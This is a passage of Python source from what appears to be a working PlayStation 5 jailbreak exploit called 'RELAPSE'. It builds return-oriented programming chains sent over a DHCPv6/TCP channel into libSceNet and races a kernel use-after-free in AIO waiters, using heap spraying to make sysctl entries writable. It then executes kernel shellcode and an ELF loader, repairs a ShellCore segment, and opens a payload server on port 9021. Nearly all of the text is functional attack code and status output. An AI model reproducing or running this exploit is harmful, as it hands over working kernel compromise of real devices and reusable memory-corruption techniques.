            args += struct.pack('<I', cid)
        for fd in valid_aio_fds:
            args += struct.pack('<I', fd)
        args += b'\x00' * 0x38  # output struct

        chain = self.stage_recv_into(ARGS_ADDR, (len(args) + 0xF) & ~0xF)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(bytes(args).ljust((len(args) + 0xF) & ~0xF, b'\x00'))
        _recv_exact(conn, 4)

        SC_STACK = 0x10000
        chain = self.stage_mmap_fd(SC_STACK, 0xFFFFFFFF, prot=3, flags=0x1002)
        self._send_chain(chain)
        sc_stack_top = _u64(_recv_exact(conn, 8)) + SC_STACK

        result_abs_off = 0x160 + len(cleanup_ids) * 4 + len(valid_aio_fds) * 4
        _phase('send_args')
        print(f'[*] Running mega shellcode (cleanup + kexp + elfldr + launch)...')
        chain = self.stage_call_shellcode(
            sc_base + post_esc_entry_off, ARGS_ADDR,
            result_offset=result_abs_off, result_size=0x38,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        result_data = _recv_exact(conn, 0x38, timeout=120)

        master_rd = struct.unpack_from('<i', result_data, 0x00)[0]
        master_wr = struct.unpack_from('<i', result_data, 0x04)[0]
        victim_rd = struct.unpack_from('<i', result_data, 0x08)[0]
        victim_wr = struct.unpack_from('<i', result_data, 0x0C)[0]
        sc_mfd = _u64(result_data, 0x10)
        sc_vfd = _u64(result_data, 0x18)
        sc_zeroed = struct.unpack_from('<i', result_data, 0x20)[0]
        sc_aio_rv = struct.unpack_from('<i', result_data, 0x24)[0]
        sc_closed = struct.unpack_from('<i', result_data, 0x28)[0]
        sc_kexp_rv = struct.unpack_from('<i', result_data, 0x2C)[0]
        sc_status = struct.unpack_from('<i', result_data, 0x30)[0]

        print(f'  pipes: master=[{master_rd},{master_wr}] victim=[{victim_rd},{victim_wr}]')
        print(f'  crossing: m_fdata=0x{sc_mfd:x} v_fdata=0x{sc_vfd:x}')
        print(f'  waiters zeroed: {sc_zeroed}/{len(cleanup_ids)}')
        print(f'  AIO cancel rv={sc_aio_rv}, fds closed={sc_closed}')
        print(f'  kexp rv={sc_kexp_rv}, status={sc_status}')
        _phase('mega_shellcode')
        if sc_status != 0:
            self._send_chain(self.stage_done(f'MEGA SHELLCODE FAIL status={sc_status}', halt=True))
            return False

        # mega2 has returned with its sysctl OIDs restored. Its crossed pipe
        # pair remains open, so restore the ShellCore bounds before finishing.
        # Keep post_esc.bin unchanged.
        repair_code_len = (len(repair_bin) + 0xF) & ~0xF
        chain = self.stage_recv_into(sc_base + POST_RETURN_REPAIR_OFFSET,
                                     repair_code_len)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(repair_bin.ljust(repair_code_len, b'\x00'))
        _recv_exact(conn, 4)

        repair_args = _pack_post_return_repair_args(
            self.LK + LK_OFFSETS['read'], self.LK + LK_OFFSETS['write'],
            (master_rd, master_wr, victim_rd, victim_wr),
            eboot_segs + dl['seg_addr'], orig_seg_addr,
            eboot_segs + dl['seg_size'], orig_seg_size)
        repair_args_len = (len(repair_args) + 0xF) & ~0xF
        chain = self.stage_recv_into(ARGS_ADDR, repair_args_len)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(repair_args.ljust(repair_args_len, b'\x00'))
        _recv_exact(conn, 4)

        print('[*] Restoring ShellCore segment via crossed pipes...')
        # stage_call_shellcode aligns the C stack to RSP % 16 == 8.
        chain = self.stage_call_shellcode(
            sc_base + POST_RETURN_REPAIR_OFFSET, ARGS_ADDR,
            result_offset=0x40, result_size=0x18,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        repair_result = _recv_exact(conn, 0x18, timeout=30)
        if len(repair_result) != 0x18:
            raise TimeoutError('post-return segment repair did not respond')
        repair_status, repair_step, after_addr, after_size = struct.unpack(
            '<iIQQ', repair_result)
        print(f'  repair status={repair_status} step={repair_step} '
              f'addr=0x{after_addr:x} size=0x{after_size:x}')
        if repair_status != 0 or after_addr != orig_seg_addr or \
                after_size != orig_seg_size:
            self._send_chain(self.stage_done('SHELLCORE SEGMENT RESTORE FAILED',
                                             halt=True))
            return False

        self._send_chain(self.stage_done(f'JAILBREAK OK kbase=0x{self.kbase:x}', halt=False))
        ack = _recv_exact(conn, 4, timeout=10)
        if ack == b'DONE':
            print(f'  [+] PS5 acknowledged thread exit')
        conn.close()
        print(f'\n{"="*64}')
        print(f'  RELAPSE: DONE — DHCPv6 thread exited, TCP closed')
        print(f'  elfldr payload server should be on port 9021')
        print(f'{"="*64}')
        return True

    # ── Diagnostics ──

    def _run_diag(self):
        tests = ['ping', 'socketpair', 'aio_submit', 'aio_poll', 'setup_mini']
        for test in tests:
            chain = self.stage_diag(test)
            print(f'  {test}: ', end='', flush=True)
            self._send_chain(chain)
            data = _recv_exact(self.conn, 8, timeout=15)
            if len(data) < 8:
                print(f'FAIL')
                self._send_chain(self.stage_done(f'DIAG FAIL: {test}', halt=True))
                return False
            print(f'OK  0x{_u32(data,0):08x} 0x{_u32(data,4):08x}')
        self._send_chain(self.stage_done('DIAG ALL OK', halt=True))
        return True

    # ── UAF helpers ──

    def _claim_fresh_group(self, aio_fds=None):
        conn = self.conn
        waiter_count = self.tune['waiters']
        all_ids = []
        n_batches = (waiter_count + 3) // 4 + 1
        for bi in range(n_batches):
            chain = self.stage_setup_batch(bi + 100, n_per_batch=4)
            self._send_chain(chain)
            hdr = _recv_exact(conn, 4)
            n = _u32(hdr)
            ids_data = _recv_exact(conn, n * 4)
            _recv_exact(conn, n * 4)  # states
            pairs_data = _recv_exact(conn, n * 8)
            for j in range(n):
                all_ids.append(_u32(ids_data, j * 4))
                if aio_fds is not None:
                    aio_fds.extend([_u32(pairs_data, j * 8), _u32(pairs_data, j * 8 + 4)])
            if len(all_ids) >= waiter_count:
                break
        group_count = min(len(all_ids), waiter_count)
        return all_ids[:group_count], group_count

    def _steer_window(self, group_ids, group_count):
        conn = self.conn
        ro = self.ro

        chain = self.stage_race_load(group_ids, group_count,
                                      ro['oid_a']['arg1Byte1'],
                                      ro['oid_b']['visible'])
        self._send_chain(chain)
        _recv_exact(conn, 4)

        chain = self.stage_race_fire(group_count)
        self._send_chain(chain)
        rv_data = _recv_exact(conn, 8)
        wait_rv = struct.unpack_from('<i', rv_data, 0)[0]
        states = _recv_exact(conn, group_count * 4)
        print(f'  steer race: multi_wait rv={wait_rv}')

        first_pending = -1
        for i in range(group_count):
            if _u32(states, i * 4) & 0xFFFF == 1:
                first_pending = i
                break
        if first_pending < 0:
            return False

        chain = self.stage_cancel_read(group_ids, first_pending, 'kern.smp.cpus')
        self._send_chain(chain)
        data = _recv_exact(conn, 8)
        read_val = _u32(data, 4)
        expected = (self.kbase + self.ro['oid_b']['arg1Value']) & 0xFFFFFFFF
        print(f'  steer verify: rv={struct.unpack_from("<i", data, 0)[0]} val=0x{read_val:x} expected=0x{expected:x}')
        return read_val == expected

    def _arm_oid(self, tag, group_ids, group_count, target1_rva, target2_rva,
                 sysctl_name):
        TEST_VAL = 0x41414141
        required_decrements = (
            (self.ro['oid_original_kind'] >> 24) -
            (self.ro['oid_writable_kind'] >> 24)
        )
        if group_count - 2 < required_decrements:
            raise RuntimeError(
                f'{tag}: need {required_decrements} cancel heads, '
                f'have at most {group_count - 2} (increase waiters to {required_decrements + 2}+)'
            )

        use_sendmsg = (self.tune['spray_mode'] == 'sendmsg' and
                       self.spray_fd is not None)
        if use_sendmsg:
            print(f'  [{tag}] using sendmsg spray (fd={self.spray_fd})')

        max_attempts = 15 if required_decrements > 1 else 5
        for attempt in range(max_attempts):
            print(f'  [{tag}] attempt {attempt+1}/{max_attempts}')

            chain = self.stage_write_test(sysctl_name, TEST_VAL)
            self._send_chain(chain)
            data = _recv_exact(self.conn, 12)
            orig = _u32(data, 0)
            readback = _u32(data, 4)

            if readback == TEST_VAL:
                print(f'    Already writable!')
                chain = self.stage_write_test(sysctl_name, orig)
                self._send_chain(chain)
                _recv_exact(self.conn, 12)
                return True

            chain = self.stage_race_load(group_ids, group_count,
                                          target1_rva, target2_rva)
            self._send_chain(chain)
            _recv_exact(self.conn, 4)

            if use_sendmsg:
                mutex_kaddr = self.kbase + self.ro['node_mutex']
                target_kaddr = self.kbase + target2_rva
                num_reqs = self.tune['requests']
                heads = group_count - 1
                for ci in range(heads):
                    if ci == 0:
                        continue
                    chain = self.stage_race_fire_spray_and_test(
                        group_count, group_ids, ci, self.spray_fd,
                        target_kaddr, mutex_kaddr,
                        sysctl_name, num_reqs, TEST_VAL)
                    self._send_chain(chain)
                    data = _recv_exact(self.conn, 12)
                    orig = _u32(data, 0)
                    readback = _u32(data, 4)
                    print(f'    cancel #{ci}: orig=0x{orig:x} rb=0x{readback:x}', end='')

                    if readback == TEST_VAL:
                        print(f' ← WRITABLE!')
                        chain = self.stage_write_test(sysctl_name, orig)
                        self._send_chain(chain)
                        _recv_exact(self.conn, 12)
                        return True
                    else:
                        print()
                continue

            chain = self.stage_race_fire(group_count)
            self._send_chain(chain)
            rv_data = _recv_exact(self.conn, 8)
            wait_rv = struct.unpack_from('<i', rv_data, 0)[0]
            states = _recv_exact(self.conn, group_count * 4)

            first_pending = -1
            state_summary = []
            for i in range(group_count):
                st = _u32(states, i * 4) & 0xFFFF
                state_summary.append(st)
                if first_pending < 0 and st in (1, 2):
                    first_pending = i
            n_pending = sum(1 for s in state_summary if s in (1, 2))
            n_done = sum(1 for s in state_summary if s not in (1, 2))
            print(f'    multi_wait rv={wait_rv}, first_pending={first_pending}, '
                  f'pending={n_pending}/{group_count} done={n_done}')
            print(f'    [diag] states: {" ".join(f"{s:x}" for s in state_summary)}')
            if n_done == 0:
                print(f'    [diag] all groups still pending — race window did not open')

            if first_pending < 0:
                continue

            mutex_kaddr = self.kbase + self.ro['node_mutex']
            num_reqs = self.tune['requests']
            heads = group_count - 1
            for ci in range(heads):
                if ci == first_pending:
                    continue
                chain = self.stage_cancel_and_test(
                    group_ids, ci, sysctl_name, TEST_VAL)
                self._send_chain(chain)
                data = _recv_exact(self.conn, 12)
                orig = _u32(data, 0)
                readback = _u32(data, 4)
                print(f'    cancel #{ci}: orig=0x{orig:x} rb=0x{readback:x}', end='')

                if readback == TEST_VAL:
                    print(f' ← WRITABLE!')
                    chain = self.stage_write_test(sysctl_name, orig)
                    self._send_chain(chain)
                    _recv_exact(self.conn, 12)
                    return True
                else:
                    print()

        return False


def bootstrap_dump_regions(N, fw, buf_data_off=None):
    """Post-GOT-leak libSceNet state to stream over TCP for diagnostics."""
    sn = fw.sn
    bdo = buf_data_off if buf_data_off is not None else sn['buf_recv']
    return [
        ('conn_fd_pool', N + bdo + 0x1000, 0x10),
        ('conn_fd_safe', N + N_OFF_CONN_FD,            0x10),
        ('buf_hdr',      N + sn['buf_hdr'],            0x40),
        ('data_start',   N + sn['data_start'],         0x20),
        ('timer_mgr',    N + sn['timer_mgr'],          0x40),
        ('session_head', N + sn['session_head'],        0x40),
    ]


def build_chain_relapse(N, LC, LK_base, base, kernel_base, ko,
                        fw=None, diag=False, buf_data_off=None):
    """Bootstrap chain: echo test + reload_loop into CHAIN_B."""
    r = Rop(N, LC, LK_base, base, fw=fw)
    sn = r.fw.sn
    buf_off = buf_data_off if buf_data_off is not None else sn['buf_recv']
    BUF = N + buf_off
    CHAIN_B = N + buf_off + 0x41E90
    RELOAD_SIZE = _RELOAD_SIZE
    CONN_FD_LOC = N + N_OFF_CONN_FD
    POOL_FD_LOC = BUF + 0x1000
    r.conn_fd_loc = CONN_FD_LOC

    mp_slot = r.pos() + 8
    r.pop_rdi(0); r.pop_rsi(0); r.call_lk('pipe2')
    r.repair_net_state()

    # Copy the accepted TCP fd from the pool location (where stage3
    # stored it) to a safe slot outside libSceNet's allocator pool,
    # so DHCPv6 receive processing cannot clobber it.
    r.align()
    r.set_args(CONN_FD_LOC, POOL_FD_LOC, 8)
    r.call_n(sn['plt_memcpy'])

    if diag:
        r.notif_tcp_later(b'B:ALIVE!')

    r.nop()
    m0 = r.pos() + 8
    r.pop_rdi(0); r.call_n(sn['sendnotif'])

    buf_slot = r.tcp_send(8)

    if diag:
        for name, addr, size in bootstrap_dump_regions(N, fw=fw, buf_data_off=buf_off):
            r.tcp_send_addr(addr, size)

    r.reload_loop(CHAIN_B, size=RELOAD_SIZE, conn_fd_loc=CONN_FD_LOC)

    echo = r.place(struct.pack('<II', 0xDEADBEEF, 0xCAFEF00D))
    r.place(b'\x00' * 1400)
    mp = r.place(b'\x00' * 8)
    s0 = r.place(b'RELAPSE BOOT\x00')

    r.set(mp_slot, r.addr(mp))
    r.set(m0, r.addr(s0))
    r.set(buf_slot, r.addr(echo))
    return r.build(auto_ending=False)
